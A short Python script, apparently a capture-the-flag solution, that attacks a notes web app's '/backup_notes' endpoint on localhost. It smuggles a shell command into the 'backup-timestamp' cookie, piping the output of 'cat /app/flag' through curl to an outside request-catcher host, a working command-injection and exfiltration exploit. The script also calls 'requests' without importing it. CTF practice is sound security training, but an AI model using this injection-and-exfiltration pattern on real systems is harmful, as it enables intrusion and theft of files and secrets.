import time

TARGET = "http://localhost:8080"
BIN = 'https://yadlmlu.request.dreamhack.games'

test_tims_stamp = time.time()
print(test_tims_stamp)

exploit = f'| curl {BIN}?c=$(cat /app/flag)'

# res = requests.post(TARGET + '/create_note', data={'content': 'test'})
# print(res.status_code)

res = requests.post(TARGET + '/backup_notes', cookies={'backup-timestamp': f'{test_tims_stamp}' + f'{exploit}'})
print(res.text)
